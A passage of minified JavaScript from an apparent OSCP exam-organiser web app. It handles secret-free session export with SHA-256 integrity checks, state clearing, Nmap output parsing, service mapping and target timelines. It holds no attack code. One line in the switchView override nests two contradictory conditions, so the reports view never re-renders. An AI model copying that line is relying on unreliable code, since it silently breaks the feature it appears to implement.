 $('#searchResults').innerHTML=scored.map(x=>{const snip=window.OSCP_SEARCH_CORE?.snippetFor?window.OSCP_SEARCH_CORE.snippetFor(x.text,clean):'';const raw=x.text.replace(/\s+/g,' ').trim();const tok=clean.split(/\s+/)[0].toLowerCase(),at=raw.toLowerCase().indexOf(tok);const fb=at<0?(raw.length>200?raw.slice(0,200)+'…':raw):(at>80?'…':'')+raw.slice(Math.max(0,at-80),at+120)+(at+120<raw.length?'…':'');const shown=snip||fb,e2=esc(shown),tk=esc(clean.split(/\s+/)[0]||''),p=tk?e2.toLowerCase().indexOf(tk.toLowerCase()):-1;const html=p>=0?e2.slice(0,p)+'<mark>'+e2.slice(p,p+tk.length)+'</mark>'+e2.slice(p+tk.length):e2;return`<div class="result" role="option" tabindex="-1"><div class="row" style="justify-content:space-between"><button class="resultTitleBtn" type="button" data-open="${esc(x.anchor)}" ${x.view?`data-view="${esc(x.view)}"`:''} title="${esc(x.path||x.title)}"><span class="resultTitle">${esc(x.title)}</span>${x.source?` <span class="resultSource">${esc(x.source)}</span>`:""}</button><button class="btn pinRef" type="button" data-pin="${esc(x.anchor)}" aria-label="Pin ${esc(x.title)}">${favorites.includes(x.anchor)?'★':'☆'} Pin</button></div><div class="resultText">${html}</div></div>`}).join('');
 $$('[data-open]').forEach(b=>b.onclick=()=>openSearchItem(b.dataset.open,b.dataset.view));$$('#searchResults .result').forEach((card,i)=>{card.style.cursor='pointer';card.onclick=e=>{if(e.target.closest('button'))return;const x=scored[i];if(x)openSearchItem(x.anchor,x.view)}});
 bindTags();$$('[data-pin]').forEach(b=>b.onclick=()=>toggleFavorite(b.dataset.pin))}


/* #514-#523: `oscp:` keys are user state; they ride in the session payload
   under `oscpColon`. The multi-tab claim is coordination state, excluded. */
/* #666: direct localStorage use is intentional — enumerates every `oscp:`
   key, which no guard helper does (same for the loops below). */
function oscpColonState(){const out={};try{for(let i=0;i<localStorage.length;i++){const k=localStorage.key(i);if(k&&k.startsWith('oscp:')&&k!=='oscp:tab-claim:v34')out[k]=localStorage.getItem(k)||''}}catch(e){}return out}
function sessionPayload(includeSecrets=false){const tg=targets.map(t=>({...t,creds:includeSecrets?(sessionSecrets[t.id]||t.creds||''):''}));const cr=credentials.map(c=>({...c,secret:includeSecrets?(sessionCredentialSecrets[c.id]||c.secret||''):''}));const set={...settings,PASSWORD:includeSecrets?settings.PASSWORD:''};return{app:'OSCP-Exam-OS',version:SESSION_SCHEMA_VERSION,exported:new Date().toISOString(),targets:tg,credentials:cr,favorites,settings:set,persistSecrets:false,activeTargetId,preflight:preflightData,
 /* #513: the clock-restore safety net must survive a profile loss. */
 lastExamStart:safeStoredJSON(STORE+'lastExamStart',null),
 /* #527: credential×service test history (lockout protection) is part of
    the session, or a restore silently re-marks everything untested. */
 credTested:safeStoredJSON(STORE+'credTested',{}),
 /* Banked checklist records travel with the session, not just the browser. */
 bankChecklist:safeStoredJSON(STORE+'bankChecklist',{}),
 /* #526: the stuck log is part of the session's exam signal. */
 stuckLog:safeStoredJSON(STORE+'stuckLog',[]),
 oscpColon:oscpColonState()}}
async function sha256Text(text){
 if(!globalThis.crypto?.subtle)throw new Error('SHA-256 integrity requires Web Crypto in this browser context');
 const digest=await crypto.subtle.digest('SHA-256',new TextEncoder().encode(String(text??'')));
 return [...new Uint8Array(digest)].map(b=>b.toString(16).padStart(2,'0')).join('');
}
function backupCanonicalText(obj){
 if(!obj||typeof obj!=='object'||Array.isArray(obj))throw new Error('Backup payload must be a JSON object');
 const clone={...obj};delete clone.integrity;return JSON.stringify(clone);
}
async function withBackupIntegrity(obj){
 if(!globalThis.crypto?.subtle)return obj;
 const digest=await sha256Text(backupCanonicalText(obj));
 return {...obj,integrity:{algorithm:'SHA-256',digest}};
}
async function verifyBackupIntegrity(obj){
 const meta=obj?.integrity;
 if(meta===undefined)return{present:false,ok:true,digest:''};
 if(!meta||typeof meta!=='object'||Array.isArray(meta)||meta.algorithm!=='SHA-256'||!/^[a-f0-9]{64}$/i.test(String(meta.digest||'')))throw new Error('Backup integrity metadata is invalid');
 if(!globalThis.crypto?.subtle)throw new Error('Backup contains SHA-256 integrity metadata but Web Crypto is unavailable');
 const actual=await sha256Text(backupCanonicalText(obj));
 if(actual.toLowerCase()!==String(meta.digest).toLowerCase())throw new Error('Backup SHA-256 integrity check failed; the file may be truncated or modified');
 return{present:true,ok:true,digest:actual};
}
async function currentStateFingerprint(){
 const payload={...sessionPayload(false)};delete payload.exported;delete payload.integrity;
 return sha256Text(JSON.stringify(payload));
}
let externalBackupMeta=safeStoredRecord(STORE+'lastExternalBackup',{at:0,kind:''});
function renderExternalBackupFreshness(){
 const el=$('#backupFreshness');if(!el)return;
 const at=Number(externalBackupMeta?.at)||0,kind=String(externalBackupMeta?.kind||'backup');
 if(!at){el.textContent='External backup: none recorded in this browser profile yet.';el.dataset.state='warn';return}
 const age=Math.max(0,Date.now()-at),minutes=Math.floor(age/60000),when=new Date(at).toLocaleString();
 el.textContent='Last external '+kind+' backup: '+when+(minutes<1?' · just now':minutes<60?' · '+minutes+'m ago':' · '+Math.floor(minutes/60)+'h ago');
 el.dataset.state=age>2*60*60*1000?'warn':'good';
}
function markExternalBackup(kind){externalBackupMeta={at:Date.now(),kind:String(kind||'session')};safeStoreSet(STORE+'lastExternalBackup',JSON.stringify(externalBackupMeta));renderExternalBackupFreshness()}
$('#exportSession').onclick=async()=>{try{const payload=await withBackupIntegrity(sessionPayload(false));downloadText('oscp-session-'+stampFile()+'.json',JSON.stringify(payload,null,2),'application/json');markExternalBackup('secret-free session');toast(payload.integrity?'Secret-free session exported · SHA-256 embedded':'Secret-free session exported · Web Crypto unavailable, checksum omitted')}catch(err){alert('Session export failed: '+err.message)}};
$('#copySessionJson').onclick=async()=>{try{const payload=await withBackupIntegrity(sessionPayload(false)),json=JSON.stringify(payload,null,2);/* R2-561: multi-hundred-KB clipboard copies can fail silently; warn first. */
 if(json.length>524288&&!confirm('Session JSON is '+(json.length/1048576).toFixed(1)+' MB — clipboard copy may fail on some browsers. Copy anyway? (Export secret-free session is the reliable backup.)'))return;const ok=await copyText(json);setCopyStatus($('#copySessionJson'),ok,payload.integrity?'Recovery JSON copied · SHA-256 embedded':'Recovery JSON copied · checksum unavailable','Copy blocked — use Export secret-free session instead');toast(ok?(payload.integrity?'Recovery JSON copied · SHA-256 embedded':'Recovery JSON copied · checksum unavailable'):'Copy blocked — use Export secret-free session instead')}catch(err){alert('Recovery copy failed: '+err.message)}};
$('#stateFingerprintBtn').onclick=async()=>{const b=$('#stateFingerprintBtn'),out=$('#stateFingerprint');if(!b||!out)return;b.disabled=true;out.textContent='Calculating SHA-256…';try{const timeout=new Promise((_,rej)=>setTimeout(()=>rej(new Error('timed out — try again')),10000));out.textContent='SHA-256 '+await Promise.race([currentStateFingerprint(),timeout])}catch(err){out.textContent='Unavailable: '+err.message}finally{b.disabled=false}};
$('#importPreflight').onchange=async e=>{const f=e.target.files[0];if(!f)return;try{assertImportFileSize(f,'Preflight JSON');const d=JSON.parse(await f.text());if(!d||!Array.isArray(d.tools)||!d.tools.every(x=>x&&typeof x.tool==='string'))throw new Error('Preflight must be an object with a tools array; each entry needs a string tool');preflightData=d;saveOps();renderCorePreflight();toast('Preflight imported')}catch(err){alert('Invalid preflight JSON: '+(err&&err.message?err.message:err))}};
function renderCorePreflight(){const root=$('#preflightBody'),sum=$('#preflightSummary');if(!root||!sum)return;if(!preflightData||!Array.isArray(preflightData.tools)){root.replaceChildren();sum.textContent='No preflight imported.';return}const core=preflightData.tools.filter(x=>(x.priority||'core')==='core'),coreMiss=core.filter(x=>!x.present).length,allMiss=preflightData.tools.filter(x=>!x.present).length;sum.textContent=`core ${core.length-coreMiss}/${core.length} · all ${preflightData.tools.length-allMiss}/${preflightData.tools.length} commands found · generated ${preflightData.generated||'unknown'}`;root.innerHTML=preflightData.tools.map(x=>`<tr><td>${esc(x.tool)}</td><td>${esc(x.priority||'legacy')}</td><td>${x.present?'✅ present':'❌ missing'}</td><td>${esc(x.version||x.path||'')}</td></tr>`).join('')}
function renderSessionStats(){renderExternalBackupFreshness();const s=$('#sessionStats');if(s)s.textContent=`${targets.length} targets · ${credentials.length} credentials · ${favorites.length} favorites · ${targets.reduce((n,t)=>n+(t.path?.length||0),0)} attack-path steps · ${targets.reduce((n,t)=>n+(t.findings?.length||0),0)} findings · ${Object.keys(safeStoredRecord(STORE+'bankChecklist',{})).length} banked flags · ${evidenceVault.length} evidence entries · ${safeStoredArray('oscp_v16_attemptLedger').length} failed reference jumps`;const st=$('#storageSummary');if(st)st.innerHTML=`<div class="row"><div><div class="opsMetric">${targets.length}</div><div class="opsMetricLabel">targets</div></div><div><div class="opsMetric">${credentials.length}</div><div class="opsMetricLabel">credentials</div></div><div><div class="opsMetric">${favorites.length}</div><div class="opsMetricLabel">pins</div></div><div><div class="opsMetric">${preflightData?.tools?.length||0}</div><div class="opsMetricLabel">preflight tools</div></div></div>`}
$('#clearV7Ops').onclick=()=>{if(!confirm('CLEAR ALL operations state from this browser?\n\nClears: targets, credentials, favorites, preflight, active target, exam clock, evidence + stuck timers, bank checklist, credential test history, strategy progress (incl. AD winning steps), rule lock, evidence list, snapshots, board/guard/expert settings, revert + submission state, settings, attempt ledger, migration log, backup record, work-state, quick notes and fatigue state. Secret persistence is switched off.\n\nA secret-free recovery snapshot will be created first.'))return;snapshotNow('before clear operations state');['targets','credentials','favorites','preflight','activeTarget','examClock','evidenceTimer','evidenceTimerLog','stuckTimer','stuckLog','bankChecklist','credTested','freshness','preExam','lastExamStart','windowsStrategy','adFastPath','adEdgePlanner','credentialRoute','rubeusRoute','accessLadder','linuxStrategy','adWinningSteps','examRuleLock','view_scrolls','last_view','evidenceVault','autosnapshots','lastSnapshotAt','boardConfig','guardConfig','expertPrefs','revertState','submissionState','settings','persistSecrets','tapFeedback','attemptLedger','migration_log','backupFreshMinutes','lastExternalBackup','secret_lint_ack_v1','advanced_mode'].forEach(k=>safeStoreRemove(STORE+k));try{applySecretPersistence(false)}catch(e){}/* #530: "Clear ALL" clears clock, timers, bank, test history and `oscp:`
   work-state (not tab-claim / runtime-error log / external-backup record). */try{for(let i=localStorage.length-1;i>=0;i--){const k=localStorage.key(i);if(k&&k.startsWith('oscp:')&&k!=='oscp:tab-claim:v34'&&k!=='oscp:runtime-errors:v34')safeStoreRemove(k)}}catch(e){}try{if(window.OSCP_STUCK_RESET?.reset)window.OSCP_STUCK_RESET.reset()}catch(e){}examClock={start:''};targets=[];credentials=[];favorites=[];preflightData=null;activeTargetId='';sessionSecrets={};sessionCredentialSecrets={};sessionOnlyTargetIds.clear();sessionOnlyCredIds.clear();settings={...defaultSettings};boardConfig={rawPlanningTarget:null};try{guardConfig=normalizeGuardConfig({})}catch(e){}expertPrefs={rotation:30,break:120};revertState=normalizeRevertState({});submissionState={};evidenceVault=[];freshnessState={rulesVerified:V13_RULE_DEFAULT};preExamState={};renderAllV7();renderClock();toast('Operations state cleared — recovery snapshot retained')};

function renderAllV7(){renderOpsSelectors();renderWorkspace();renderCredentialMatrix();renderReport();renderCorePreflight();renderSessionStats()}
function validateTargetImportObject(o){
 if(!o||!Array.isArray(o.targets)||o.targets.some(x=>!x||typeof x!=='object'||!validRecordId(String(x.id||''))))throw new Error('targets missing or invalid target ID');
 const ids=o.targets.map(x=>String(x.id));if(new Set(ids).size!==ids.length)throw new Error('duplicate target IDs');return o.targets;
}
function prepareTargetImport(incoming){const nextSecrets={},nextTargets=incoming.map(upgradeTarget);nextTargets.forEach(t=>{if(t.creds)nextSecrets[t.id]=t.creds;if(!persistSecrets)t.creds=''});return{targets:nextTargets,secrets:nextSecrets}}



const oldSwitchView=switchView;
switchView=function(id){oldSwitchView(id);if(id==='workspaceView')renderWorkspace();if(id==='credentialsView')renderCredentialMatrix();if(id==='graphView')if(id==='reportsView')renderReport();if(id==='sessionView'){renderCorePreflight();renderSessionStats()}};


/* ===== V8 Scan Intake / Command Builder / Exam Board / Timeline ===== */
window.__OSCP_CORE_STAGE__='v8';
const V8_SERVICE_MAP={
  21:{name:'FTP',tag:'[PORT:21]'},22:{name:'SSH',tag:'[PORT:22]'},23:{name:'TELNET',tag:'[PORT:23]'},25:{name:'SMTP',tag:'[PORT:25]'},
  53:{name:'DNS',tag:'[PORT:53]'},80:{name:'HTTP',tag:'[WEB:ENUM]'},88:{name:'KERBEROS',tag:'[AD:KERBEROS]'},110:{name:'POP3',tag:'[PORT:110]'},
  111:{name:'RPC',tag:'[PORT:111]'},135:{name:'MSRPC',tag:'[PORT:135]'},139:{name:'NETBIOS',tag:'[PORT:445]'},143:{name:'IMAP',tag:'[PORT:143]'},
  161:{name:'SNMP',tag:'[PORT:161]'},389:{name:'LDAP',tag:'[AD:LDAP]'},443:{name:'HTTPS',tag:'[WEB:ENUM]'},
  445:{name:'SMB',tag:'[PORT:445]'},465:{name:'SMTP',tag:'[PORT:25]'},587:{name:'SMTP',tag:'[PORT:25]'},636:{name:'LDAPS',tag:'[AD:LDAP]'},873:{name:'RSYNC',tag:'[PORT:873]'},1433:{name:'MSSQL',tag:'[PORT:1433]'},
  1521:{name:'ORACLE',tag:'[PORT:1521]'},2049:{name:'NFS',tag:'[LINUX:NFS]'},2375:{name:'DOCKER',tag:'[PORT:2375]'},2376:{name:'DOCKER',tag:'[PORT:2375]'},3268:{name:'LDAP',tag:'[AD:LDAP]'},3269:{name:'LDAPS',tag:'[AD:LDAP]'},3306:{name:'MYSQL',tag:'[PORT:3306]'},
  3389:{name:'RDP',tag:'[PORT:3389]'},5432:{name:'POSTGRES',tag:'[PORT:5432]'},5900:{name:'VNC',tag:'[PORT:5900]'},5985:{name:'WINRM',tag:'[PORT:5985]'},
  5986:{name:'WINRM-HTTPS',tag:'[PORT:5985]'},6379:{name:'REDIS',tag:'[PORT:6379]'},8080:{name:'HTTP-ALT',tag:'[WEB:ENUM]'},9200:{name:'ELASTICSEARCH',tag:'[PORT:9200]'},
  8443:{name:'HTTPS-ALT',tag:'[WEB:ENUM]'},993:{name:'IMAP',tag:'[PORT:143]'},995:{name:'POP3',tag:'[PORT:110]'},27017:{name:'MONGODB',tag:'[PORT:27017]'}
};
/* Canonicalize services from BOTH port and Nmap service/product text —
   port-only routing hides non-standard-port surfaces. */
function canonicalServiceName(p){
 const port=+p?.port||0,text=`${p?.service||''} ${p?.product||''} ${p?.extra||''}`.toLowerCase();
 // Prefer an explicit Nmap/banner service identity over the conventional port.
 // OSCP targets deliberately move services; port 443 can be SSH and port 22 can be HTTP.
 if(/docker(?:\s|$)|docker api/.test(text))return'DOCKER';
 if(/elasticsearch/.test(text))return'ELASTICSEARCH';
 if(/pop3/.test(text))return'POP3';
 if(/imap/.test(text))return'IMAP';
 if(/microsoft-ds|netbios-ssn|\bsmb\b/.test(text))return'SMB';
 if(/\bssh\b/.test(text))return'SSH';
 if(/\bftp\b/.test(text))return'FTP';
 if(/\bsmtp\b/.test(text))return'SMTP';
 if(/globalcatldap|ldaps|\bldap\b/.test(text))return'LDAP';
 if(/\bmsrpc\b|\bdcerpc\b|endpoint mapper|\bepmap\b/.test(text))return'MSRPC';
 if(/wsman|winrm/.test(text))return'WINRM';
 if(/ms-wbt-server|\brdp\b/.test(text))return'RDP';
 if(/ms-sql-s|mssql/.test(text))return'MSSQL';
 if(/postgres|postgresql/.test(text))return'POSTGRES';
 if(/mysql/.test(text))return'MYSQL';
 if(/redis/.test(text))return'REDIS';
 if(/mongodb/.test(text))return'MONGODB';
 if(/\bsnmp\b/.test(text))return'SNMP';
 if(/\bnfs\b|mountd/.test(text))return'NFS';
 if(/\bvnc\b/.test(text))return'VNC';
 if(/telnet/.test(text))return'TELNET';
 if(/rsync/.test(text))return'RSYNC';
 if(/oracle|tns/.test(text))return'ORACLE';
 if(/kerberos/.test(text))return'KERBEROS';
 // Nmap commonly labels WSMan as generic http/https on 5985/5986; preserve the
 // protocol unless the banner identified a different specific service above.
 if((port===5985||port===5986)&&/(?:https?|httpapi|wsman|winrm)/.test(text))return'WINRM';
 if(/(?:^|\s)(?:https?|ssl\/http|http-proxy|http-alt)(?:\s|$)|web server/.test(text))return'WEB';
 // DNS/domain is intentionally late because the word "domain" can appear in unrelated product text.
 if(/^(?:domain|dns)(?:\s|$)|\bdns\b/.test(text))return'DNS';
 const fixed=V8_SERVICE_MAP[port]?.name||'';
 return {HTTP:'WEB',HTTPS:'WEB','HTTP-ALT':'WEB','HTTPS-ALT':'WEB',NETBIOS:'SMB',LDAPS:'LDAP','WINRM-HTTPS':'WINRM',RPC:'RPCBIND'}[fixed]||fixed;
}

let scanPreviewHosts=[];
/* Scaled scoring (exams from 1 Dec 2026): 400/500 passes. Raw points are
   planning only — never a pass mark; no 70-point threshold anywhere. */
const OSCP_RAW_POINTS_MAX=100;
const SCALED_SCORING_BANNER='Scaled scoring — raw totals are planning only. From 1 Dec 2026, 400/500 passes; attempt every machine and submit even if raw looks low.';
function maxRawPoints(){if(!targets.length)return OSCP_RAW_POINTS_MAX;const ad=targets.some(t=>t.role==='dc')?40:0;const solo=targets.filter(t=>!['dc','ad-member','pivot'].includes(t.role)).length*20;return Math.min(OSCP_RAW_POINTS_MAX,Math.max(20,ad+solo))}
function rawPlanningTarget(){const v=Number(boardConfig&&boardConfig.rawPlanningTarget);return Number.isFinite(v)&&v>0&&v<=maxRawPoints()?Math.round(v):null}
function saveBoardConfig(){try{safeStoreSet(STORE+'boardConfig',JSON.stringify(boardConfig))}catch(e){}}
let boardConfig=safeStoredRecord(STORE+'boardConfig',{rawPlanningTarget:null});
/* R2-564: a legacy passTarget is a 70-point-framing number — it must not
   become a raw-points planning target. Clear it; set a fresh target. */
if(boardConfig&&typeof boardConfig.rawPlanningTarget==='undefined'&&typeof boardConfig.passTarget==='number'){delete boardConfig.passTarget;boardConfig={...boardConfig,rawPlanningTarget:null};console.warn('[OSCP] Legacy planning target cleared (old 70-point framing) — set a fresh raw-points planning target.');try{toast('Legacy planning target cleared — set a fresh raw-points planning target')}catch(e){}}
let selectedCmdTemplate='triage';

function normalizePortRecord(p){
 if(!p||typeof p!=='object'||Array.isArray(p))return null;
 const port=Number.parseInt(String(p.port),10);if(!Number.isInteger(port)||port<1||port>65535)return null;
 const clean=(v,max=240)=>String(v??'').replace(/[\u0000-\u001f\u007f]/g,' ').trim().slice(0,max),rawProto=clean(p.proto||'tcp',12).toLowerCase(),proto=/^[a-z0-9_-]{1,12}$/.test(rawProto)?rawProto:'tcp',rawState=clean(p.state||'open',24).toLowerCase(),state=/^(?:open|open\|filtered|filtered|closed)$/.test(rawState)?rawState:'open';
 return{port,proto,state,service:clean(p.service,100),product:clean(p.product,240),version:clean(p.version,160),extra:clean(p.extra,240)};
}
function upgradeV8Target(t){
 t=upgradeTarget(t);
 t.ports=Array.isArray(t.ports)?t.ports.map(normalizePortRecord).filter(Boolean):[];
 t.timeline=Array.isArray(t.timeline)?t.timeline:[];
 t.pointsPossible=Number.isFinite(+t.pointsPossible)?+t.pointsPossible:0;
 t.pointsAwarded=Number.isFinite(+t.pointsAwarded)?+t.pointsAwarded:0;
 t.lastActivity=t.lastActivity||t.updated||Date.now();
 return t;
}
targets=targets.map(upgradeV8Target);
const v8OriginalNewTarget=newTarget;
newTarget=function(){return upgradeV8Target(v8OriginalNewTarget())};

/* R2 #476 (3 Dec 2026): the v7 legacy migration block (with its v9HasV8State
   guard) was deleted — state-migration.js runs first and already migrates
   v7 state to v16 and removes the old keys. */
function logEvent(t,type,text,meta={}){
 if(!t)return;
 t.timeline=t.timeline||[];
 t.timeline.push({id:(crypto.randomUUID?crypto.randomUUID():Date.now()+'-'+Math.random()),at:Date.now(),type,text,meta});
 if(t.timeline.length>250)t.timeline=t.timeline.slice(-250);
 t.lastActivity=Date.now();t.updated=Date.now();
}
function portLabel(p){return `${p.port}/${p.proto||'tcp'} ${p.service||''}${p.product?' · '+p.product:''}${p.version?' '+p.version:''}`.trim()}
function inferFromPorts(host){
 const open=(host.ports||[]).filter(p=>p.state!=='closed'),nums=new Set(open.map(p=>+p.port)),services=new Set(open.map(canonicalServiceName).filter(Boolean));
 const signals=[],tags=[];
 let role='unknown';
 if(services.has('WEB')){signals.push('web');tags.push('[WEB:ENUM]')}
 if(nums.has(88)&&nums.has(389)&&nums.has(445)&&nums.has(53)){role='dc';signals.push('domain-creds');tags.push('[AD:FLOW]')}
 else if(['SMB','RDP','WINRM'].some(x=>services.has(x))){role='windows'}
 else if(['SSH','NFS'].some(x=>services.has(x))){role='linux'}
 if(services.has('NFS'))tags.push('[LINUX:NFS]');
 if(services.has('SMB'))tags.push('[PORT:445]');
 if(services.has('WINRM'))tags.push('[PORT:5985]');
 return {role,signals:[...new Set(signals)],tags:[...new Set(tags)]};
}
function parseNmapXML(text){
 const doc=new DOMParser().parseFromString(text,'application/xml');
 if(doc.querySelector('parsererror'))throw new Error('Invalid XML');
 return [...doc.querySelectorAll('host')].map(h=>{
   const addr=h.querySelector('address[addrtype="ipv4"]')?.getAttribute('addr')||h.querySelector('address')?.getAttribute('addr')||'';
   const host=h.querySelector('hostnames hostname')?.getAttribute('name')||'';
   const ports=[...h.querySelectorAll('ports port')].map(p=>{
     const svc=p.querySelector('service'),state=p.querySelector('state')?.getAttribute('state')||'';
     return {port:+p.getAttribute('portid'),proto:p.getAttribute('protocol')||'tcp',state,
       service:svc?.getAttribute('name')||'',product:svc?.getAttribute('product')||'',version:svc?.getAttribute('version')||'',extra:svc?.getAttribute('extrainfo')||''};
   }).filter(p=>p.state==='open'||p.state==='open|filtered');
   return {ip:addr,host,ports};
 }).filter(h=>h.ip);
}
function parseGrepable(text){
 const out=[];
 for(const line of text.split(/\r?\n/)){
  if(!line.startsWith('Host:')||!line.includes('Ports:'))continue;
  const m=line.match(/^Host:\s+(\S+)\s+\((.*?)\).*?Ports:\s+(.+)$/);if(!m)continue;
  const ports=m[3].split(',').map(x=>x.trim()).map(x=>{const f=x.split('/');return {port:+f[0],state:f[1],proto:f[2]||'tcp',service:f[4]||'',product:(f[6]||'').trim(),version:''}}).filter(p=>p.state==='open'||p.state==='open|filtered');
  out.push({ip:m[1],host:m[2]||'',ports});
 }
 return out;
}
function parseNormalNmapFixed(text){
 const out=[];let cur=null;
 for(const raw of text.split(/\r?\n/)){
  const line=raw.trimEnd();
  let m=line.match(/^Nmap scan report for (?:(.*?) \()?((?:\d{1,3}\.){3}\d{1,3})(?:\))?$/);
  if(m){cur={ip:m[2],host:(m[1]||'').trim(),ports:[]};out.push(cur);continue}
  if(!cur)continue;
  m=line.match(/^(\d+)\/(tcp|udp)\s+(open(?:\|filtered)?)\s+(\S+)(?:\s+(.*))?$/);
  if(m)cur.ports.push({port:+m[1],proto:m[2],state:m[3],service:m[4],product:m[5]||'',version:''});
 }
 return out;
}
function parseIPList(text){
 const seen=new Set(),out=[];
 for(const line of text.split(/\r?\n/)){const v=line.trim().split(/\s+/)[0];if(/^(?:\d{1,3}\.){3}\d{1,3}$/.test(v)&&!seen.has(v)){seen.add(v);out.push({ip:v,host:'',ports:[]})}}
 return out;
}
function parseScanText(text){
 text=String(text??'');if(text.length>MAX_TEXT_INTAKE_CHARS)throw new Error('Scan input exceeds the 10 MB text safety limit');const s=text.trim();if(!s)return[];
 let hosts=[];
 if(s.startsWith('<?xml')||s.includes('<nmaprun')){hosts=parseNmapXML(s)}
 else if(s.includes('Host:')&&s.includes('Ports:')){hosts=parseGrepable(s)}
 else if(s.includes('Nmap scan report for')){hosts=parseNormalNmapFixed(s)}
 else hosts=parseIPList(s);
 hosts.forEach(h=>Object.assign(h,inferFromPorts(h)));return hosts;
}
function mergeScanPreview(list){
 const map=new Map(scanPreviewHosts.map(h=>[h.ip,h]));
 list.forEach(h=>{
  const old=map.get(h.ip);
  if(!old)map.set(h.ip,h);
  else{const pm=new Map((old.ports||[]).map(p=>[p.proto+':'+p.port,p]));(h.ports||[]).forEach(p=>pm.set(p.proto+':'+p.port,p));old.ports=[...pm.values()];if(h.host)old.host=h.host;Object.assign(old,inferFromPorts(old))}
 });
 scanPreviewHosts=[...map.values()];renderScanPreview();
}
function renderScanPreview(){
 const root=$('#scanPreview'),stats=$('#scanStats');if(!root)return;
 const totalPorts=scanPreviewHosts.reduce((n,h)=>n+h.ports.length,0),dcs=scanPreviewHosts.filter(h=>h.role==='dc').length,web=scanPreviewHosts.filter(h=>h.signals.includes('web')).length;
 stats.innerHTML=`<div class="intakeStat"><b>${scanPreviewHosts.length}</b><br><span class="muted">hosts</span></div><div class="intakeStat"><b>${totalPorts}</b><br><span class="muted">open ports</span></div><div class="intakeStat"><b>${web}</b><br><span class="muted">web hosts</span></div><div class="intakeStat"><b>${dcs}</b><br><span class="muted">DC-like</span></div>`;
 $('#importScanTargets').disabled=!scanPreviewHosts.length;
 root.innerHTML=scanPreviewHosts.length?scanPreviewHosts.map(h=>`<div class="scanHost"><div class="row" style="justify-content:space-between"><div><b>${esc(h.ip)}</b>${h.host?` · ${esc(h.host)}`:''} <span class="chip">${esc(h.role)}</span></div><div class="chips">${(h.tags||[]).map(t=>`<span class="chip">${esc(t)}</span>`).join('')}</div></div><div class="portChips">${h.ports.length?h.ports.map(p=>`<span class="portChip ${[22,80,88,389,443,445,5985,2049].includes(+p.port)?'hot':''}">${esc(portLabel(p))}</span>`).join(''):'<span class="muted">No port data — IP-only import</span>'}</div></div>`).join(''):'No scan parsed.';
}
async function processScanFiles(files){for(const f of files){try{assertImportFileSize(f,'Scan input');mergeScanPreview(parseScanText(await f.text()))}catch(e){toast(`Could not parse ${f.name}: ${e.message}`)}}}
$('#scanFiles').onchange=e=>processScanFiles([...e.target.files]);
$('#parsePastedScan').onclick=()=>{if(!$('#scanPaste').value.trim()){toast('Paste scan output first, then parse.');return}try{mergeScanPreview(parseScanText($('#scanPaste').value))}catch(e){alert(e.message)}};
$('#clearScanPreview').onclick=()=>{scanPreviewHosts=[];$('#scanPaste').value='';renderScanPreview()};
const drop=$('#scanDrop');['dragenter','dragover'].forEach(ev=>drop.addEventListener(ev,e=>{e.preventDefault();drop.classList.add('drag')}));['dragleave','drop'].forEach(ev=>drop.addEventListener(ev,e=>{e.preventDefault();drop.classList.remove('drag')}));drop.addEventListener('drop',e=>processScanFiles([...e.dataTransfer.files]));
$('#importScanTargets').onclick=()=>{
 const merge=$('#scanMerge').checked,auto=$('#scanAutoSignals').checked,doLog=$('#scanAddTimeline').checked;let created=0,updated=0;
 scanPreviewHosts.forEach(h=>{
  let t=merge?targets.find(x=>x.ip===h.ip):null;
  if(!t){t=upgradeV8Target(newTarget());t.ip=h.ip;targets.push(t);created++}else updated++;
  if(h.host&&!t.host)t.host=h.host;
  const pm=new Map((t.ports||[]).map(p=>[p.proto+':'+p.port,p]));h.ports.forEach(p=>pm.set(p.proto+':'+p.port,p));t.ports=[...pm.values()].sort((a,b)=>a.port-b.port);
  if(t.ports.some(p=>p.proto==='tcp'))t.status.tcp=true;if(t.ports.some(p=>p.proto==='udp'))t.status.udp=true;
  if(auto){const inf=inferFromPorts(t);if(t.role==='unknown'||t.role==='web')t.role=inf.role==='unknown'&&h.signals.includes('web')?'web':inf.role;t.signals=[...new Set([...(t.signals||[]),...inf.signals])]}
  if(doLog)logEvent(t,'scan',`Imported scan: ${t.ports.map(p=>p.port+'/'+p.proto).join(', ')||'host discovered'}`);
 });
 if(!activeTargetId&&targets.length)activeTargetId=targets[0].id;saveTargets();renderAllV8();toast(`Scan imported: ${created} created, ${updated} updated`);
};

function resumeData(t){
 if(!t)return null;const recs=recommendActions(t),last=(t.timeline||[]).slice(-1)[0],ports=(t.ports||[]).filter(p=>p.state!=='closed');
 return {last,recs,ports,next:(t.next||[]).filter(Boolean)};
}
function resumeHTML(t){
 const r=resumeData(t);if(!r)return'<div class="muted">No active target.</div>';
 return `<div class="row" style="justify-content:space-between"><div><b>${esc(targetLabel(t))}</b> · ${esc(t.stage)} · <span class="conf ${confClass(t.confidence)}">${esc(confLabel(t.confidence))}</span></div><span class="tiny">${r.last?new Date(r.last.at).toLocaleTimeString():'no timeline yet'}</span></div>
 <div style="margin-top:8px"><b>Last change:</b> ${r.last?esc(r.last.text):'No recorded activity yet.'}</div>
 <div style="margin-top:8px"><b>Open:</b> ${r.ports.length?r.ports.slice(0,12).map(p=>`<span class="portChip">${esc(p.port+'/'+p.proto+' '+(p.service||''))}</span>`).join(' '):'<span class="muted">no imported ports</span>'}</div>
 <div style="margin-top:8px"><b>Resume with:</b><ol class="resumeNext">${(r.next.length?r.next:r.recs.slice(0,3).map(x=>x.title)).map(x=>`<li>${esc(x)}</li>`).join('')}</ol></div>${window.__oscpBankReturn?'<div style="margin-top:8px"><button class="btn" id="workspaceReturnToBank" type="button">↩ Return to Bank — proof path kept in work-state Evidence</button></div>':''}`;
}
function renderTimeline(t){
 const root=$('#workspaceTimeline');if(!root||!t)return;const items=(t.timeline||[]).slice().reverse();
 root.innerHTML=items.length?items.map(e=>`<div class="timelineItem"><div class="timelineType">${esc(e.type)}</div><div>${esc(e.text)}</div><div class="timelineTime">${new Date(e.at).toLocaleString()} (${esc(Intl.DateTimeFormat().resolvedOptions().timeZone||'local time')})</div></div>`).join(''):'<div class="muted">No activity recorded yet.</div>';
}
$('#quickLogAdd').onclick=()=>{const t=activeTarget(),txt=$('#quickLogText').value.trim();if(!t||!txt)return;logEvent(t,$('#quickLogType').value,txt);$('#quickLogText').value='';saveTargets();renderWorkspace();};
function renderServices(t){
 const root=$('#workspaceServices');if(!root||!t)return;
